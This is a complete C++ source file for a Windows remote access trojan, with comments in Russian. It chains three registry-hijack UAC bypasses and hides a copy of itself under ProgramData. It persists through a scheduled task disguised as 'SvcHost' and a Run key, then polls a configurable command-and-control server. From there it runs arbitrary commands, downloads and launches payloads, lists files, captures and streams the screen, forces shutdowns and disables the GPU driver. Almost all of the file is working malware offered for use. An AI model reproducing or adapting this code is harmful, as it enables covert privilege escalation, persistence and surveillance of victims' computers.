// language: C++, file: agent/agent.cpp, target: Windows 10/11, MSVC /std:c++17
// *RAT: GPU, explorer, power, screen + тихий UAC bypass + задача SvcHost от админа*
#define _WIN32_WINNT 0x0A00
#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <wininet.h>
#include <gdiplus.h>
#include <setupapi.h>
#include <devguid.h>
#include <string>
#include <vector>
#include <thread>
#include <atomic>
#include <fstream>
#include <sstream>
#include <filesystem>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "setupapi.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

// ═══════════ КОНФИГ ═══════════
static const wchar_t* C2 = L"http://127.0.0.1:8080"; // ЗАМЕНИ на свой IP/домен
static const wchar_t* TASK_NAME = L"SvcHost";
static const wchar_t* INSTALL_DIR = L"C:\\ProgramData\\Caches";
static const wchar_t* INSTALL_EXE = L"C:\\ProgramData\\Caches\\agent.exe";
// ══════════════════════════════

static std::wstring g_agentId;
static std::atomic<bool> g_streaming{false};
static std::atomic<bool> g_running{true};

// ---------- утилиты ----------
std::string W2U8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, nullptr, 0, nullptr, nullptr);
    std::string s(n - 1, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, s.data(), n - 1, nullptr, nullptr);
    return s;
}
std::wstring U82W(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
    std::wstring w(n - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, w.data(), n - 1);
    return w;
}
std::wstring AppData() {
    wchar_t* p = nullptr;
    SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, nullptr, &p);
    std::wstring r = p; CoTaskMemFree(p);
    return r + L"\\Microsoft\\Windows\\Caches";
}

// ---------- проверка админа ----------
bool IsAdmin() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = nullptr;
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(nullptr, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    return isAdmin != FALSE;
}

// ---------- имя пользователя ----------
std::wstring CurrentUser() {
    wchar_t user[256] = {0};
    DWORD usz = 256;
    if (!GetUserNameW(user, &usz)) return L"";
    return user;
}

// ---------- UAC bypass 1: fodhelper ----------
bool UacFodhelper(const std::wstring& exe) {
    HKEY k;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
        L"Software\\Classes\\ms-settings\\Shell\\Open\\command",
        0, nullptr, 0, KEY_WRITE, nullptr, &k, nullptr) != ERROR_SUCCESS) return false;
    std::wstring cmd = L"\"" + exe + L"\"";
    RegSetValueExW(k, nullptr, 0, REG_SZ, (const BYTE*)cmd.c_str(),
        (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));
    RegSetValueExW(k, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(wchar_t));
    RegCloseKey(k);
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    wchar_t fod[] = L"C:\\Windows\\System32\\fodhelper.exe";
    bool ok = CreateProcessW(fod, nullptr, nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi) != FALSE;
    if (ok) { WaitForSingleObject(pi.hProcess, 4000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
    RegDeleteKeyW(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings\\Shell\\Open\\command");
    return ok;
}

// ---------- UAC bypass 2: computerdefaults ----------
bool UacComputerDefaults(const std::wstring& exe) {
    HKEY k;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
        L"Software\\Classes\\ms-settings\\Shell\\Open\\command",
        0, nullptr, 0, KEY_WRITE, nullptr, &k, nullptr) != ERROR_SUCCESS) return false;
    std::wstring cmd = L"\"" + exe + L"\"";
    RegSetValueExW(k, nullptr, 0, REG_SZ, (const BYTE*)cmd.c_str(),
        (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));
    RegSetValueExW(k, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(wchar_t));
    RegCloseKey(k);
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    wchar_t cd[] = L"C:\\Windows\\System32\\computerdefaults.exe";
    bool ok = CreateProcessW(cd, nullptr, nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi) != FALSE;
    if (ok) { WaitForSingleObject(pi.hProcess, 4000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
    RegDeleteKeyW(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings\\Shell\\Open\\command");
    return ok;
}

// ---------- UAC bypass 3: sdclt ----------
bool UacSdclt(const std::wstring& exe) {
    HKEY k;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
        L"Software\\Classes\\exefile\\shell\\runas\\command",
        0, nullptr, 0, KEY_WRITE, nullptr, &k, nullptr) != ERROR_SUCCESS) return false;
    std::wstring cmd = L"\"" + exe + L"\"";
    RegSetValueExW(k, nullptr, 0, REG_SZ, (const BYTE*)cmd.c_str(),
        (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    wchar_t sd[] = L"C:\\Windows\\System32\\sdclt.exe";
    bool ok = CreateProcessW(sd, nullptr, nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi) != FALSE;
    if (ok) { WaitForSingleObject(pi.hProcess, 4000); CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
    RegDeleteKeyW(HKEY_CURRENT_USER, L"Software\\Classes\\exefile\\shell\\runas\\command");
    return ok;
}

// ---------- копия в ProgramData ----------
bool CopyToInstallDir() {
    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (_wcsicmp(self, INSTALL_EXE) == 0) return true;
    CreateDirectoryW(L"C:\\ProgramData\\Caches", nullptr);
    if (!CopyFileW(self, INSTALL_EXE, FALSE)) return false;
    SetFileAttributesW(INSTALL_EXE, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    return true;
}

// ---------- создание XML + импорт задачи ----------
bool TaskExists(const std::wstring& name) {
    std::wstring cmd = L"schtasks /query /tn \"" + name + L"\" >nul 2>&1";
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    std::wstring c = cmd;
    bool ok = CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi) != FALSE;
    if (ok) {
        WaitForSingleObject(pi.hProcess, 4000);
        DWORD code = 0; GetExitCodeProcess(pi.hProcess, &code);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
        return code == 0;
    }
    return false;
}

bool ImportTaskFromXml(const std::wstring& xmlPath) {
    std::wstring cmd = L"schtasks /create /tn \"" + std::wstring(TASK_NAME) +
                       L"\" /xml \"" + xmlPath + L"\" /f";
    STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
    std::wstring c = cmd;
    bool ok = CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi) != FALSE;
    if (!ok) return false;
    WaitForSingleObject(pi.hProcess, 5000);
    DWORD code = 0; GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    return code == 0;
}

bool SetupTask() {
    std::wstring user = CurrentUser();
    if (user.empty()) user = L"SYSTEM";

    std::wstring xml = LR"(<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
<RegistrationInfo><Description>System Host Service</Description></RegistrationInfo>
<Triggers>
  <LogonTrigger><Enabled>true</Enabled><UserId>)" + user + LR"(</UserId><Delay>PT15S</Delay></LogonTrigger>
</Triggers>
<Principals>
  <Principal id="Author">
    <UserId>)" + user + LR"(</UserId>
    <LogonType>InteractiveToken</LogonType>
    <RunLevel>HighestAvailable</RunLevel>
  </Principal>
</Principals>
<Settings>
  <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
  <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
  <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
  <AllowHardTerminate>true</AllowHardTerminate>
  <StartWhenAvailable>true</StartWhenAvailable>
  <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
  <Priority>7</Priority>
</Settings>
<Actions Context="Author">
  <Exec><Command>C:\ProgramData\Caches\agent.exe</Command></Exec>
</Actions>
</Task>)";

    wchar_t tmpPath[MAX_PATH];
    GetTempPathW(MAX_PATH, tmpPath);
    std::wstring xmlPath = std::wstring(tmpPath) + L"svc.xml";
    std::ofstream f(xmlPath, std::ios::binary);
    unsigned char bom[2] = { 0xFF, 0xFE };
    f.write((const char*)bom, 2);
    f.write((const char*)xml.data(), xml.size() * 2);
    f.close();

    bool ok = ImportTaskFromXml(xmlPath);
    DeleteFileW(xmlPath.c_str());
    return ok && TaskExists(TASK_NAME);
}

// ---------- UAC каскад ----------
bool TryUacBypass() {
    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    std::wstring exe = self;
    if (UacFodhelper(exe)) { Sleep(1500); if (IsAdmin()) return true; }
    if (UacComputerDefaults(exe)) { Sleep(1500); if (IsAdmin()) return true; }
    if (UacSdclt(exe)) { Sleep(1500); if (IsAdmin()) return true; }
    return false;
}

// ---------- bootstrap ----------
void BootstrapAdmin() {
    if (!IsAdmin()) {
        TryUacBypass();
        if (!IsAdmin()) return; // не получилось — работаем как пользователь
    }
    CopyToInstallDir();
    if (!TaskExists(TASK_NAME)) SetupTask();
}

// ---------- самоустановка (резерв) ----------
void SelfInstall() {
    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    std::wstring dst = AppData() + L"\\agent.exe";
    CreateDirectoryW(AppData().c_str(), nullptr);
    if (_wcsicmp(self, dst.c_str()) != 0) CopyFileW(self, dst.c_str(), FALSE);
    HKEY k;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) {
        RegSetValueExW(k, L"SvcHost", 0, REG_SZ,
            (const BYTE*)dst.c_str(), (DWORD)((dst.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(k);
    }
}

// ---------- id ----------
std::wstring MakeAgentId() {
    wchar_t host[64] = L"?"; DWORD sz = sizeof(host);
    GetComputerNameW(host, &sz);
    HKEY k; std::wstring guid;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Cryptography",
        0, KEY_READ, &k) == ERROR_SUCCESS) {
        wchar_t buf[128]; DWORD sz2 = sizeof(buf);
        if (RegQueryValueExW(k, L"MachineGuid", nullptr, nullptr, (LPBYTE)buf, &sz2) == ERROR_SUCCESS)
            guid = buf;
        RegCloseKey(k);
    }
    std::wstring id = host; id += L"-"; id += guid.substr(0, 8);
    return id;
}

// ---------- HTTP ----------
std::string HttpGet(const std::wstring& url) {
    HINTERNET hI = InternetOpenW(L"Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, nullptr, nullptr, 0);
    if (!hI) return {};
    HINTERNET hU = InternetOpenUrlW(hI, url.c_str(), nullptr, 0,
        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hU) { InternetCloseHandle(hI); return {}; }
    std::string out; char buf[4096]; DWORD rd;
    while (InternetReadFile(hU, buf, sizeof(buf), &rd) && rd) out.append(buf, rd);
    InternetCloseHandle(hU); InternetCloseHandle(hI);
    return out;
}

std::string HttpPost(const std::wstring& path, const std::string& body) {
    HINTERNET hI = InternetOpenW(L"Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, nullptr, nullptr, 0);
    if (!hI) return {};
    std::wstring url = std::wstring(C2) + path;
    URL_COMPONENTSW uc{ sizeof(uc) };
    wchar_t host[256], pathBuf[256];
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = pathBuf; uc.dwUrlPathLength = 256;
    InternetCrackUrlW(url.c_str(), 0, 0, &uc);

    HINTERNET hC = InternetConnectW(hI, host, uc.nPort, nullptr, nullptr, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hC) { InternetCloseHandle(hI); return {}; }
    HINTERNET hR = HttpOpenRequestW(hC, L"POST", pathBuf, nullptr, nullptr, nullptr,
        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hR) { InternetCloseHandle(hC); InternetCloseHandle(hI); return {}; }

    std::wstring hdr = L"Content-Type: application/json\r\nX-Agent-Id: " + g_agentId + L"\r\n";
    HttpSendRequestW(hR, hdr.c_str(), (DWORD)hdr.size(), (LPVOID)body.data(), (DWORD)body.size());

    std::string resp; char buf[4096]; DWORD rd;
    while (InternetReadFile(hR, buf, sizeof(buf), &rd) && rd) resp.append(buf, rd);
    InternetCloseHandle(hR); InternetCloseHandle(hC); InternetCloseHandle(hI);
    return resp;
}

// ---------- base64 ----------
static const char* B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
std::string B64Enc(const std::vector<BYTE>& d) {
    std::string o; o.reserve(((d.size() + 2) / 3) * 4);
    for (size_t i = 0; i < d.size(); i += 3) {
        DWORD v = d[i] << 16;
        if (i + 1 < d.size()) v |= d[i + 1] << 8;
        if (i + 2 < d.size()) v |= d[i + 2];
        o.push_back(B64[(v >> 18) & 63]); o.push_back(B64[(v >> 12) & 63]);
        o.push_back(i + 1 < d.size() ? B64[(v >> 6) & 63] : '=');
        o.push_back(i + 2 < d.size() ? B64[v & 63] : '=');
    }
    return o;
}
std::vector<BYTE> B64Dec(const std::string& s) {
    std::vector<int> t(256, -1);
    for (int i = 0; i < 64; i++) t[(int)B64[i]] = i;
    std::vector<BYTE> o; int v = 0, b = -8;
    for (unsigned char c : s) {
        if (c == '=') break;
        if (t[c] == -1) continue;
        v = (v << 6) + t[c]; b += 6;
        if (b >= 0) { o.push_back((v >> b) & 0xFF); b -= 8; }
    }
    return o;
}

// ---------- json ----------
std::string JGet(const std::string& json, const std::string& key) {
    std::string k = "\"" + key + "\":";
    size_t p = json.find(k);
    if (p == std::string::npos) return {};
    p += k.size();
    while (p < json.size() && (json[p] == ' ' || json[p] == '\t')) p++;
    if (p >= json.size()) return {};
    if (json[p] == '"') {
        size_t e = p + 1;
        while (e < json.size() && json[e] != '"') { if (json[e] == '\\' && e + 1 < json.size()) e++; e++; }
        return json.substr(p + 1, e - p - 1);
    }
    if (json[p] == 'n') return {};
    size_t e = p;
    while (e < json.size() && json[e] != ',' && json[e] != '}') e++;
    return json.substr(p, e - p);
}

// ---------- GPU ----------
std::wstring FindDisplayDeviceId() {
    HDEVINFO di = SetupDiGetClassDevsW(&GUID_DEVCLASS_DISPLAY, nullptr, nullptr, DIGCF_PRESENT);
    if (di == INVALID_HANDLE_VALUE) return {};
    SP_DEVINFO_DATA d{ sizeof(d) };
    std::wstring id;
    for (DWORD i = 0; SetupDiEnumDeviceInfo(di, i, &d); i++) {
        wchar_t buf[512]; DWORD need;
        if (SetupDiGetDeviceInstanceIdW(di, &d, buf, 512, &need)) { id = buf; break; }
    }
    SetupDiDestroyDeviceInfoList(di);
    return id;
}

std::string RunCmd(const std::wstring& cmd, bool hidden) {
    SECURITY_ATTRIBUTES sa{ sizeof(sa), nullptr, TRUE };
    HANDLE rPipe, wPipe;
    if (!CreatePipe(&rPipe, &wPipe, &sa, 0)) return "pipe_fail";
    SetHandleInformation(rPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdOutput = wPipe; si.hStdError = wPipe;
    si.wShowWindow = hidden ? SW_HIDE : SW_SHOW;
    PROCESS_INFORMATION pi{};
    std::wstring c = cmd;
    if (!CreateProcessW(nullptr, c.data(), nullptr, nullptr, TRUE,
        hidden ? CREATE_NO_WINDOW : 0, nullptr, nullptr, &si, &pi)) {
        CloseHandle(rPipe); CloseHandle(wPipe); return "create_fail";
    }
    CloseHandle(wPipe);
    std::string out; char buf[4096]; DWORD rd;
    while (ReadFile(rPipe, buf, sizeof(buf), &rd, nullptr) && rd) out.append(buf, rd);
    WaitForSingleObject(pi.hProcess, 30000);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(rPipe);
    return out;
}

// ---------- скриншот ----------
std::string ScreenshotB64() {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hScreen = GetDC(nullptr);
    HDC hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBmp = CreateCompatibleBitmap(hScreen, w, h);
    SelectObject(hMem, hBmp);
    BitBlt(hMem, 0, 0, w, h, hScreen, 0, 0, SRCCOPY);

    Gdiplus::Bitmap bmp(hBmp, nullptr);
    IStream* stream = nullptr;
    CreateStreamOnHGlobal(nullptr, TRUE, &stream);
    CLSID jpgClsid;
    CLSIDFromString(L"{557CF401-1A04-11D3-9A73-0000F81EF32E}", &jpgClsid);
    bmp.Save(stream, &jpgClsid, nullptr);

    HGLOBAL hg = nullptr;
    GetHGlobalFromStream(stream, &hg);
    SIZE_T sz = GlobalSize(hg);
    void* ptr = GlobalLock(hg);
    std::vector<BYTE> data((BYTE*)ptr, (BYTE*)ptr + sz);
    GlobalUnlock(hg);
    stream->Release();
    DeleteObject(hBmp); DeleteDC(hMem); ReleaseDC(nullptr, hScreen);
    return B64Enc(data);
}

// ---------- команды ----------
std::string HandleCommand(const std::string& cmdName, const std::string& args) {
    if (cmdName == "restart_driver") {
        auto id = FindDisplayDeviceId();
        if (id.empty()) return "no_display_device";
        return RunCmd(L"pnputil /restart-device \"" + id + L"\"", true);
    }
    if (cmdName == "disable_driver") {
        auto id = FindDisplayDeviceId();
        if (id.empty()) return "no_display_device";
        return RunCmd(L"pnputil /disable-device \"" + id + L"\"", true);
    }
    if (cmdName == "enable_driver") {
        auto id = FindDisplayDeviceId();
        if (id.empty()) return "no_display_device";
        return RunCmd(L"pnputil /enable-device \"" + id + L"\"", true);
    }
    if (cmdName == "shutdown") { RunCmd(L"shutdown /s /t 3 /f", true); return "shutting_down"; }
    if (cmdName == "reboot")   { RunCmd(L"shutdown /r /t 3 /f", true); return "rebooting"; }

    if (cmdName == "ls") {
        std::wstring p = U82W(args.empty() ? "C:\\" : args);
        std::error_code ec;
        std::wstringstream ss;
        for (auto& e : std::filesystem::directory_iterator(p, ec)) {
            ss << e.path().filename().wstring() << L"\n";
        }
        return W2U8(ss.str());
    }

    if (cmdName == "upload") {
        size_t bar = args.find('|');
        if (bar == std::string::npos) return "bad_args";
        std::wstring name = U82W(args.substr(0, bar));
        auto data = B64Dec(args.substr(bar + 1));
        std::wstring path = AppData() + L"\\" + name;
        std::ofstream f(path, std::ios::binary);
        f.write((const char*)data.data(), data.size());
        return W2U8(L"saved " + path + L" (" + std::to_wstring(data.size()) + L" bytes)");
    }

    if (cmdName == "install") {
        size_t bar = args.find('|');
        if (bar == std::string::npos) return "bad_args";
        std::wstring name = U82W(args.substr(0, bar));
        auto data = B64Dec(args.substr(bar + 1));
        std::wstring path = AppData() + L"\\" + name;
        std::ofstream f(path, std::ios::binary);
        f.write((const char*)data.data(), data.size());
        f.close();
        STARTUPINFOW si{ sizeof(si) }; PROCESS_INFORMATION pi{};
        CreateProcessW(path.c_str(), nullptr, nullptr, nullptr, FALSE,
            CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
        if (pi.hProcess) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
        return "installed_and_launched";
    }

    if (cmdName == "run") {
        bool hidden = args.size() >= 2 && args.substr(0, 2) == "bg";
        std::string rest = args.size() > 3 ? args.substr(3) : "";
        std::wstring w = U82W(rest);
        if (hidden) { RunCmd(w, true);  return "spawned_bg"; }
        else        { RunCmd(w, false); return "spawned_fg"; }
    }

    if (cmdName == "screenshot")      return ScreenshotB64();
    if (cmdName == "screen_stream_on")  { g_streaming = true;  return "stream_on"; }
    if (cmdName == "screen_stream_off") { g_streaming = false; return "stream_off"; }
    if (cmdName == "ping") return "pong";

    return "unknown_command";
}

// ---------- poller ----------
void Poller() {
    while (g_running) {
        std::string resp = HttpGet(std::wstring(C2) + L"/poll?aid=" + g_agentId);
        std::string cmd = JGet(resp, "cmd");
        std::string args = JGet(resp, "args");
        if (!cmd.empty()) {
            std::string result = HandleCommand(cmd, args);
            std::string esc; esc.reserve(result.size() + 16);
            for (char c : result) {
                if (c == '"' || c == '\\') esc.push_back('\\');
                if (c == '\n') { esc += "\\n"; continue; }
                if (c == '\r') continue;
                esc.push_back(c);
            }
            std::string body = "{\"aid\":\"" + W2U8(g_agentId) +
                "\",\"cmd\":\"" + cmd + "\",\"result\":\"" + esc + "\"}";
            HttpPost(L"/result", body);
        }
        Sleep(2500);
    }
}

// ---------- streamer ----------
void Streamer() {
    while (g_running) {
        if (g_streaming) {
            std::string b64 = ScreenshotB64();
            std::string body = "{\"aid\":\"" + W2U8(g_agentId) +
                "\",\"stream\":\"" + b64 + "\"}";
            HttpPost(L"/stream", body);
            Sleep(500);
        } else {
            Sleep(500);
        }
    }
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    CoInitialize(nullptr);
    Gdiplus::GdiplusStartupInput gsi;
    ULONG_PTR tok; Gdiplus::GdiplusStartup(&tok, &gsi, nullptr);

    HANDLE mtx = CreateMutexW(nullptr, TRUE, L"Global\\SvcHost_Agent");
    if (!mtx || GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    g_agentId = MakeAgentId();
    if (g_agentId.empty() || g_agentId.size() < 4) g_agentId = L"AGENT-PC";

    BootstrapAdmin();  // UAC каскад + копия + задача
    SelfInstall();     // резерв: HKCU\Run + копия в AppData

    std::thread t1(Poller);
    std::thread t2(Streamer);
    while (g_running) Sleep(1000);
    t1.join(); t2.join();
    CoUninitialize();
    return 0;
}
